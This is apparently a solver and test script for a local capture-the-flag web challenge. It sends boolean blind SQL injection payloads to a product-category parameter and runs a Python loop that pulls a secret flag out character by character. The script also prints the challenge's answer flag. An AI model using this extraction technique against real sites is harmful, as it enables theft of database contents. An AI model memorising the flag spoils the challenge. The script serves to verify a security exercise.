#!/usr/bin/env bash
set -e
cd "$(dirname "$0")"
PORT=8014
FLAG="OWL{bl1nd_4ll3y_b00l34n_0r4cl3_pwn3d_14d5f9}"
BASE="http://127.0.0.1:$PORT"
echo "=== challenge-14-blind-alley ==="
docker compose up -d --build
for i in $(seq 1 40); do curl -sf $BASE/ >/dev/null && break || sleep 1; done
echo "[+] up"
if curl -sf $BASE/ | grep -q "$FLAG"; then echo "FAIL leaked on homepage"; exit 1; fi
if curl -sf "$BASE/products?category=strings" | grep -q "$FLAG"; then echo "FAIL leaked via normal query"; exit 1; fi
# oracle: valid vs invalid
curl -s "$BASE/products?category=strings" | grep -q "Owl Guitar" || { echo "FAIL baseline true"; exit 1; }
curl -s "$BASE/products?category=nosuchcat" | grep -q "No products found" || { echo "FAIL baseline false"; exit 1; }
# boolean true/false via injection
T="strings' AND '1'='1' -- "
F="strings' AND '1'='2' -- "
curl -s "$BASE/products?category=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$T")" | grep -q "Owl Guitar" || { echo "FAIL blind true"; exit 1; }
curl -s "$BASE/products?category=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$F")" | grep -q "No products found" || { echo "FAIL blind false"; exit 1; }
echo "[+] boolean oracle OK"
# full extraction via python stdlib
GOT=$(python3 - "$BASE" <<'EOF'
import sys, urllib.parse, urllib.request
BASE = sys.argv[1]
ALPHA = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_{}"
def ask(cond):
    q = f"strings' AND ({cond}) -- "
    body = urllib.request.urlopen(BASE + "/products?category=" + urllib.parse.quote(q), timeout=5).read().decode()
    return "Owl Guitar" in body
assert ask("(SELECT count(*) FROM secrets)=1"), "secrets table not found"
flag = ""
for pos in range(1, 60):
    for ch in ALPHA:
        if ask(f"substr((SELECT v FROM secrets WHERE k='flag'),{pos},1)='{ch}'"):
            flag += ch
            break
    else:
        break
    if flag.endswith("}"):
        break
print(flag)
EOF
)
echo "[+] extracted: $GOT"
[ "$GOT" = "$FLAG" ] || { echo "FAIL extraction mismatch"; exit 1; }
echo "[PASS] boolean blind SQLi → flag"
docker compose down
